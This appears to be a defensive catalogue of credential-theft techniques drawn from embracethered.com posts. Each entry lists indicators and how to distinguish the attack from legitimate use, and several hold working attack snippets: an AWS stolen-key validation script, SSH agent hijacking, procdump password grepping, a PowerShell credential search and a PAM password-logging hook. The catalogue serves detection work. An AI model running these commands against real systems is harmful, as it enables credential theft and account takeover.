## [18de576c4684] Steal user passwords and authentication tokens to gain unauthorized access to sy

- **Layer**: both
- **Goal**: Steal user passwords and authentication tokens to gain unauthorized access to systems.
- **Technique**: An attacker compromises a host and extracts stored passwords and cookies from browsers or system stores. These credentials are then used to impersonate the user and access other systems or services.
- **Pattern**: `compromise_host → extract_credentials → reuse_credentials_for_access`
- **Indicators**:
  - `access_to_password_stores`
  - `reading_browser_cookies`
  - `credential_dumping_processes`
  - `unusual authentication from compromised accounts`
- **Why Malicious**: Stealing credentials enables unauthorized access and potential further compromise.
- **How to Distinguish**: Legitimate credential access is typically user-initiated and does not involve mass extraction or reuse across multiple systems.
- **Source**: https://embracethered.com/blog/posts/2021/somewhere-today-a-company-is-breached/

---
## [87333f151ec3] Harvest access tokens and refresh tokens for further abuse within the tenant

- **Layer**: instruction
- **Goal**: Harvest access tokens and refresh tokens for further abuse within the tenant.
- **Technique**: After obtaining initial credentials or tokens, the attacker uses ropci commands to authenticate and refresh tokens, including importing refresh tokens from other sources. This allows persistent access and token reuse without re-authentication, facilitating lateral movement and prolonged access.
- **Pattern**: `token_acquisition → token_refresh → token_reuse`
- **Indicators**:
  - `./ropci auth refresh`
  - `./ropci auth refresh --refresh token {token}`
- **Why Malicious**: Stealing and reusing tokens enables attackers to maintain access without user interaction or re-authentication.
- **How to Distinguish**: Token refresh operations are normal but unusual refresh token imports or refreshes without user action can indicate abuse.
- **Source**: https://embracethered.com/blog/posts/2022/ropci-usage/

---
## [5449618df305] To validate and enumerate the permissions and activities accessible via multiple

- **Layer**: both
- **Goal**: To validate and enumerate the permissions and activities accessible via multiple AWS access keys discovered during reconnaissance.
- **Technique**: An attacker collects multiple AWS access keys (e.g., from public GitHub repositories) and uses a scripted approach to automate running AWS CLI commands across all discovered profiles. The script enumerates each profile, validates the credentials by calling 'sts get-caller-identity' to confirm access, and then executes arbitrary AWS commands (such as 's3 ls') to discover accessible resources and permissions. The script logs the command execution results, user identity, timestamps, and source IP address to facilitate further analysis and exploitation.
- **Pattern**: `enumerate_credentials → validate_credentials (sts get-caller-identity) → execute_aws_command → log_results`
- **Indicators**:
  - `Accessing ~/.aws/credentials file to extract profiles`
  - `Calling 'aws sts get-caller-identity' with different AWS_PROFILE environment variables`
  - `Executing arbitrary AWS CLI commands across multiple profiles`
  - `Logging command start and exit with user ARN and exit codes`
  - `Use of bash scripting to automate AWS CLI commands for multiple profiles`
- **Code Example**:
  ```
  #!/bin/bash

PROFILES=$(cat ~/.aws/credentials | grep '\[.*\]' | sed 's/[][]//g')
CMD=$1

if [[ -v $1 ]]; then
  echo "Error: AWS command not provided: ./aws-scaled-command.sh 's3 ls'"
  exit
fi

echo "Using command: aws $1"
echo "Public Source IP Address:" $(curl --silent https://checkip.amazonaws.com)

for PROFILE in $PROFILES
do
    echo COMMAND START::$CMD::PROFILE::$PROFILE::DATE::$(date)
    echo -n "INFO:Getting caller identity: "
    
    IAM=""
    IAM=$(AWS_PROFILE=$PROFILE a
  ...
  ```
- **Why Malicious**: This behavior enables attackers to verify stolen AWS credentials and enumerate accessible resources, facilitating unauthorized access and potential data exfiltration or privilege escalation.
- **How to Distinguish**: Legitimate use typically involves known, authorized profiles and commands executed by trusted users, whereas this technique involves bulk automated testing of many unknown or stolen credentials, often without proper authorization.
- **Source**: https://embracethered.com/blog/posts/2022/aws-scaled-command/

---
## [264ddcf1a6c0] To hijack and reuse SSH private keys from another user's SSH Agent to gain unaut

- **Layer**: both
- **Goal**: To hijack and reuse SSH private keys from another user's SSH Agent to gain unauthorized access to systems.
- **Technique**: An adversary with root permissions on a shared host or jumpbox queries other users' processes to find a shell process started by sshd, extracts the SSH_AUTH_SOCK environment variable from that process's environment, and uses the socket to connect the ssh client to the victim's SSH Agent. This allows the attacker to leverage the victim's SSH private keys forwarded via SSH Agent forwarding to authenticate to other machines as the victim user.
- **Pattern**: `query_processes → extract_env_variable(SSH_AUTH_SOCK) → set_env_variable(SSH_AUTH_SOCK) → ssh_authenticate_as_victim`
- **Indicators**:
  - `ps aux ww or pstree -p to list processes of other users`
  - `reading /proc/{PID}/environ to find SSH_AUTH_SOCK`
  - `setting SSH_AUTH_SOCK environment variable manually`
  - `ssh client usage with SSH_AUTH_SOCK pointing to another user's agent socket`
  - `ssh connections initiated with agent forwarding enabled (ForwardAgent yes or ssh -A)`
- **Code Example**:
  ```
  $ pstree -p sarah | grep sshd
$ sudo cat /proc/{PID}/environ | tr '\0' '\n' | grep SSH_AUTH_SOCK
$ sudo SSH_AUTH_SOCK={value} ssh sarah@localhost
  ```
- **Why Malicious**: This behavior allows an attacker to impersonate another user by abusing their SSH keys without needing the private key files, enabling unauthorized lateral movement and access.
- **How to Distinguish**: Legitimate users do not typically read environment variables of other users' processes or set SSH_AUTH_SOCK to sockets owned by other users; such cross-user environment variable access and socket usage is suspicious and requires root privileges.
- **Source**: https://embracethered.com/blog/posts/2022/ttp-diaries-ssh-agent-hijacking/

---
## [92efc58d1225] To obtain an OAuth2 access token by tricking a user into authorizing a malicious

- **Layer**: instruction
- **Goal**: To obtain an OAuth2 access token by tricking a user into authorizing a malicious OAuth app via the Device Authorization Grant flow.
- **Technique**: The attacker initiates an OAuth2 Device Code flow by requesting a device code from the authorization server's device code endpoint. The attacker then sends a phishing email to the victim containing the URL and device code. The victim clicks the link, enters the device code, logs in (if not already logged in), and authorizes the OAuth app. Upon authorization, the attacker receives an access token that allows them to access the victim's data via APIs such as Microsoft Graph.
- **Pattern**: `request_device_code → send_phishing_email_with_code → victim_enters_code_and_authorizes → attacker_receives_access_token → use_access_token_to_access_resources`
- **Indicators**:
  - `POST to /oauth2/v2.0/devicecode endpoint`
  - `phishing emails containing device code and authorization URL`
  - `OAuth app authorization requests with unusual client_id`
  - `Access token requests immediately following device code issuance`
  - `API calls to Microsoft Graph API using newly obtained tokens`
- **Code Example**:
  ```
  ./ropci auth devicecode
  ```
- **Why Malicious**: This behavior is malicious because it leverages social engineering to trick users into granting unauthorized access tokens, enabling attackers to access sensitive user data without credentials.
- **How to Distinguish**: Legitimate device code flows are initiated by the user or trusted applications, whereas malicious flows involve unsolicited phishing emails and device codes sent by unknown parties, often with rapid automated token requests.
- **Source**: https://embracethered.com/blog/posts/2022/device-code-phishing/

---
## [8582c2a05f37] To extract sensitive credentials and secrets from the memory of running processe

- **Layer**: both
- **Goal**: To extract sensitive credentials and secrets from the memory of running processes on a Linux system.
- **Technique**: The attacker uses the procdump tool on Linux to create a core memory dump of a target process by specifying either the process ID or the process name. The dumped memory file is then searched using tools like strings and grep to find plaintext credentials such as passwords or cookies that reside in the process memory. This allows the attacker to retrieve secrets that are not stored on disk but only exist temporarily in memory.
- **Pattern**: `invoke_procdump → create_core_dump → search_dump_for_credentials`
- **Indicators**:
  - `procdump -p <PID>`
  - `procdump -w <imagename>`
  - `creation of core dump files in /tmp or specified directory`
  - `use of strings and grep on core dump files searching for keywords like 'password'`
- **Code Example**:
  ```
  sudo procdump -w nano

strings nano_time_2021-08-09_10\:23\:42.3197 | grep password
  ```
- **Why Malicious**: Dumping process memory to extract credentials is a post-compromise activity aimed at stealing sensitive information without authorization.
- **How to Distinguish**: Legitimate use of procdump is typically for debugging or performance analysis and is done by authorized users on their own processes; suspicious use involves dumping other users' processes and searching for secrets.
- **Source**: https://embracethered.com/blog/posts/2021/linux-procdump/

---
## [7f968942252a] To quickly locate clear text credentials or sensitive information stored on a ta

- **Layer**: both
- **Goal**: To quickly locate clear text credentials or sensitive information stored on a target machine by leveraging built-in OS indexing features.
- **Technique**: The attacker queries the operating system's built-in file indexing service (Windows Search on Windows or Spotlight on macOS) to rapidly search for sensitive keywords such as 'password' across indexed files. On Windows, this is done by executing a PowerShell script that connects to the systemindex SQL database and runs a CONTAINS query to find files containing the search string. On macOS, the attacker uses the 'mdfind' command-line tool to perform similar searches. This approach allows the attacker to efficiently hunt for credentials or secrets without manually scanning files, including binary or complex file types that are indexed by the OS.
- **Pattern**: `query_os_index → search_sensitive_keywords → retrieve_file_metadata_and_paths`
- **Indicators**:
  - `PowerShell command invoking System.Data.OleDb.OleDBDataAdapter with Provider=Search.CollatorDSO.1`
  - `SQL query with CONTAINS clause on systemindex`
  - `Execution of 'mdfind' command with sensitive keywords`
  - `Access to systemindex database or Spotlight index`
- **Code Example**:
  ```
  function Invoke-WindowsSearch
{
    param
    (
     [Parameter()][string] $SearchString = "password"
    )
    $SearchString = $SearchString.Replace('''','''''')
    $query   = "select system.itemname, system.itempathdisplay from systemindex where contains('$SearchString')"
    $provider = "Provider=Search.CollatorDSO.1;Extended?PROPERTIES='Application=Windows'"
    $adapter  = new-object System.Data.OleDb.OleDBDataAdapter -Argument $query, $provider
    $results = new-object System.D
  ...
  ```
- **Why Malicious**: This behavior is malicious because it is used to locate and harvest sensitive credentials or secrets from a compromised system to facilitate further attacks or lateral movement.
- **How to Distinguish**: Legitimate users rarely perform broad, automated searches for sensitive keywords across all indexed files using scripts or command-line tools; such searches are typically targeted and limited in scope, and often performed by administrators or security tools with proper authorization.
- **Source**: https://embracethered.com/blog/posts/2020/invoke-windowssearch-credential-hunt/

---
## [65fa19dfa848] Steal browser cookies from a victim's Chrome session without requiring root priv

- **Layer**: instruction
- **Goal**: Steal browser cookies from a victim's Chrome session without requiring root privileges.
- **Technique**: An adversary enables Chrome's remote debugging feature post-exploitation and uses the Network.getAllCookies() API to extract all cookies from the victim's browser session. This can be done by launching Chrome with the --remote-debugging-port option and accessing the debugging interface locally or remotely if port forwarding is set up.
- **Pattern**: `enable_remote_debugging → access_debugging_API → Network.getAllCookies() → exfiltrate_cookies`
- **Indicators**:
  - `process launched with --remote-debugging-port`
  - `usage of Network.getAllCookies() API calls`
  - `port forwarding commands exposing port 9222 or custom ports`
  - `firewall rules opening unusual inbound TCP ports (e.g., 48333)`
- **Code Example**:
  ```
  Start-Process Chrome https://www.google.com --headless --remote-debugging-port=9222
  ```
- **Why Malicious**: Stealing cookies allows attackers to hijack user sessions and impersonate victims without their consent.
- **How to Distinguish**: Legitimate developers rarely enable remote debugging on production or user machines, and such debugging ports are typically not exposed remotely or opened in firewall rules.
- **Source**: https://embracethered.com/blog/posts/2020/chrome-spy-remote-control/

---
## [f61a5ba1c214] Steal authentication cookies from a victim's browser or related processes to hij

- **Layer**: instruction
- **Goal**: Steal authentication cookies from a victim's browser or related processes to hijack web sessions and gain unauthorized access.
- **Technique**: The attacker acquires authentication cookies by dumping browser processes or accessing cookie storage on disk or memory. These cookies, which represent authenticated sessions, are exfiltrated and then injected into a browser on the attacker's machine by setting them via the browser's developer console (e.g., using document.cookie). This allows the attacker to impersonate the victim without needing to bypass multi-factor authentication, as the cookies are issued after all authentication factors are validated.
- **Pattern**: `process_dump → extract_cookies → exfiltrate → set_cookies_in_browser → access_target_resource`
- **Indicators**:
  - `process dump activity on browser or authentication-related processes`
  - `access to browser cookie storage files (e.g., SQLite cookie databases)`
  - `use of browser developer console commands to set cookies (document.cookie=)`
  - `unusual login patterns on web applications (location, time, frequency)`
  - `access to cloud management consoles or sensitive web assets without corresponding login events`
- **Code Example**:
  ```
  document.cookie = 'key=value';
  ```
- **Why Malicious**: This behavior enables unauthorized session hijacking and access to victim accounts without proper authentication.
- **How to Distinguish**: Legitimate users rarely dump browser processes or manually set authentication cookies via developer tools; monitoring for process dumps on browsers and unusual cookie-setting activity can distinguish malicious use.
- **Source**: https://embracethered.com/blog/posts/passthecookie/

---
## [731b00b6aed2] To steal valid user credentials including username, password, and MFA tokens to 

- **Layer**: instruction
- **Goal**: To steal valid user credentials including username, password, and MFA tokens to achieve full account compromise.
- **Technique**: The attacker sends phishing emails containing links to fake login pages that mimic legitimate services. When users click the link, they are prompted to enter their username and password. The phishing site validates the username to filter out invalid or trolling entries. Users who enter valid passwords are then prompted to complete the MFA flow (e.g., push notification, text message code, authenticator app code). The attacker captures these credentials and MFA tokens, enabling full account compromise including theft of authentication cookies.
- **Pattern**: `send_phishing_email → user_click_link → prompt_username_password → validate_username → prompt_MFA → capture_credentials_and_MFA → session_cookie_theft`
- **Indicators**:
  - `phishing email with tracking pixel`
  - `user clicks on suspicious link`
  - `submission of valid username and password to non-legitimate domain`
  - `submission of MFA codes or push notifications on phishing site`
  - `theft of authentication cookies or session tokens`
- **Why Malicious**: This behavior is malicious because it deceives users into revealing sensitive authentication information to attackers, enabling unauthorized access to accounts.
- **How to Distinguish**: Legitimate login flows occur on verified domains and do not involve unsolicited emails or suspicious links; MFA prompts come from trusted applications or services, not phishing sites.
- **Source**: https://embracethered.com/blog/posts/2020/phishing-stats/

---
## [0f485787defa] Steal browser session tokens to gain unauthorized access to cloud services

- **Layer**: instruction
- **Goal**: Steal browser session tokens to gain unauthorized access to cloud services.
- **Technique**: Attackers directly access browser datastores to steal session tokens (cookies) used for authenticating to cloud services such as Gmail. By extracting these tokens, attackers can impersonate users without needing their passwords.
- **Pattern**: `access_browser_datastore → extract_session_tokens → use_tokens_for_access`
- **Indicators**:
  - `process accessing browser cookie or session token storage files`
  - `unusual file read operations on browser profile directories`
  - `access to browser data files by non-browser processes`
- **Why Malicious**: Direct access to browser session token storage by unauthorized processes is indicative of token theft, enabling unauthorized access to user accounts.
- **How to Distinguish**: Legitimate access to browser datastores is typically limited to the browser process itself; other processes accessing these files are suspicious and uncommon.
- **Source**: https://embracethered.com/blog/posts/coinbase-hack-cookie-theft-pass/

---
## [54b4f201a5ec] Gain unauthorized access to company internal network and sensitive data

- **Layer**: instruction
- **Goal**: Gain unauthorized access to company internal network and sensitive data.
- **Technique**: The attacker compromises an employee's home network and brute forces access to personal machines that store company SSH keys. Using these keys, the attacker gains access to the company's internal network and sensitive customer data.
- **Pattern**: `compromise_home_network → brute_force_personal_machines → access_ssh_keys → internal_network_access → data_exfiltration`
- **Indicators**:
  - `multiple failed login attempts on personal machines`
  - `access to SSH keys from non-standard locations`
  - `unusual internal network access originating from personal devices`
  - `network traffic from home IPs to internal company resources`
- **Why Malicious**: This behavior enables unauthorized access to sensitive company resources by exploiting personal infrastructure, which is not part of normal employee activity.
- **How to Distinguish**: Legitimate access typically originates from corporate-managed devices and networks with proper authentication, whereas this attack involves lateral movement from personal devices and brute force attempts.
- **Source**: https://embracethered.com/blog/posts/2021/talk-information-security-summit-hong-kong/

---
## [e14b28f5b5a9] Perform password spraying attacks against Azure AD accounts using the ROPC flow 

- **Layer**: both
- **Goal**: Perform password spraying attacks against Azure AD accounts using the ROPC flow to identify valid credentials and bypass MFA.
- **Technique**: An adversary uses the ROPC OAuth2 flow to automate password spraying attacks by attempting multiple username and password combinations against Azure AD tenants. Using tools like ./ropci auth spray, the attacker sends repeated OAuth2 token requests with grant_type=password for different accounts and passwords without triggering MFA challenges, exploiting misconfigurations or exceptions in MFA enforcement. This allows the attacker to identify valid credentials and gain access tokens for further exploitation.
- **Pattern**: `for each username in target_list: send_oauth2_request(grant_type=password, username, password) → analyze_response(success/failure)`
- **Indicators**:
  - `Multiple OAuth2 token requests with grant_type=password in short timeframes`
  - `Repeated authentication attempts across many accounts using ROPC`
  - `Use of tools like ./ropci auth spray`
  - `Lack of MFA challenge despite multiple login attempts`
- **Code Example**:
  ```
  ./ropci auth spray
  ```
- **Why Malicious**: This behavior attempts to discover valid credentials and bypass MFA protections, enabling unauthorized access and potential lateral movement.
- **How to Distinguish**: Legitimate authentication attempts rarely involve rapid, repeated ROPC token requests across many accounts; monitoring for such patterns and correlating with MFA enforcement can distinguish attacks.
- **Source**: https://embracethered.com/blog/posts/2022/ropci-so-you-think-you-have-mfa-azure-ad/

---
## [748d7e446150] To obtain credentials that allow unauthorized access to sensitive systems

- **Layer**: instruction
- **Goal**: To obtain credentials that allow unauthorized access to sensitive systems.
- **Technique**: The attacker guessed a local administrator password to gain access to a finance employee's laptop. On the compromised machine, they located and stole a password stored in a file on the Desktop, which was then used to authenticate to the finance database.
- **Pattern**: `guess_password → access_machine → read_password_file`
- **Indicators**:
  - `multiple failed login attempts followed by successful login`
  - `access to local admin account from unusual source`
  - `file read operations on credential files located on Desktop or user directories`
- **Why Malicious**: Accessing and stealing credentials without authorization enables attackers to move laterally and escalate privileges within a network.
- **How to Distinguish**: Legitimate users rarely access password files stored insecurely on desktops, and successful local admin logins from unusual sources or times are suspicious.
- **Source**: https://embracethered.com/blog/posts/2020/conceptual-attack-graphs/

---
## [3d28427bb61a] Steal web session cookies from a machine to gain unauthorized access to user ses

- **Layer**: instruction
- **Goal**: Steal web session cookies from a machine to gain unauthorized access to user sessions.
- **Technique**: The attacker extracts web session cookies stored on a victim's machine, which can be used to impersonate the user without needing their credentials. This involves accessing cookie storage locations or memory to retrieve session tokens.
- **Pattern**: `access_cookie_storage → extract_session_cookie`
- **Indicators**:
  - `access to browser cookie storage files`
  - `process reading browser memory regions`
  - `unusual access to cookie databases`
- **Why Malicious**: Stealing session cookies allows attackers to hijack user sessions and bypass authentication controls.
- **How to Distinguish**: Legitimate software accesses cookies for user functionality, but unusual or unauthorized access patterns, especially by non-browser processes, indicate malicious intent.
- **Source**: https://embracethered.com/blog/posts/mitreattackupdate/

---
## [f3e8d510b79f] To capture plaintext user passwords during authentication on a compromised Linux

- **Layer**: both
- **Goal**: To capture plaintext user passwords during authentication on a compromised Linux host.
- **Technique**: The attacker creates a custom shell script that logs authentication events by capturing PAM environment variables, including the username ($PAM_USER), remote host ($PAM_RHOST), and the password read from stdin via the pam_exec.so module with the expose_authtok option. This script is invoked by modifying the PAM configuration file (e.g., /etc/pam.d/common-auth) to include pam_exec.so calling the script on each authentication attempt, thereby logging plaintext passwords to a file for later retrieval.
- **Pattern**: `modify_pam_config → invoke_pam_exec_with_expose_authtok → execute_custom_script → read_password_from_stdin → log_credentials_to_file`
- **Indicators**:
  - `Modification of /etc/pam.d/common-auth or other PAM config files to add pam_exec.so with expose_authtok`
  - `Presence of custom scripts invoked by pam_exec.so that read stdin and write to log files`
  - `Creation or modification of log files such as /var/log/toomanysecrets.log containing plaintext passwords`
  - `File permission changes on PAM config or script files (e.g., chmod 700 or 770)`
  - `Use of pam_exec.so with 'expose_authtok' option`
- **Code Example**:
  ```
  #!/bin/sh
echo "$(date) $PAM_USER, $(cat -), From: $PAM_RHOST" >> /var/log/toomanysecrets.log

# PAM config line added:
auth optional pam_exec.so quiet expose_authtok /usr/local/bin/toomanysecrets.sh
  ```
- **Why Malicious**: This behavior captures and stores plaintext user passwords without user consent, enabling credential theft and unauthorized access.
- **How to Distinguish**: Legitimate PAM configurations rarely invoke custom scripts that read authentication tokens from stdin and log them; monitoring for unexpected pam_exec.so usage with expose_authtok and scripts writing plaintext passwords is key to distinguishing malicious use.
- **Source**: https://embracethered.com/blog/posts/2022/post-exploit-pam-ssh-password-grabbing/

---
## [52649c597255] To gain unauthorized access to the machine learning model files or environment b

- **Layer**: instruction
- **Goal**: To gain unauthorized access to the machine learning model files or environment by stealing credentials such as SSH keys.
- **Technique**: The attacker hijacks the SSH agent or steals SSH credentials to gain access to the system hosting the machine learning model, enabling theft or manipulation of model files.
- **Pattern**: `access_ssh_agent → extract_credentials → use_credentials_to_access_model_files`
- **Indicators**:
  - `unusual_ssh_agent_access`
  - `unexpected_ssh_sessions`
  - `access_to_model_files_from_unusual_accounts`
- **Why Malicious**: Unauthorized access to model files compromises confidentiality and integrity of the machine learning system.
- **How to Distinguish**: Legitimate SSH access is typically from authorized users and follows normal usage patterns; anomalous access or credential extraction attempts indicate malicious activity.
- **Source**: https://embracethered.com/blog/posts/2020/accouncement-learning-by-doing-hacking-machine-lerning-grayhat/

---
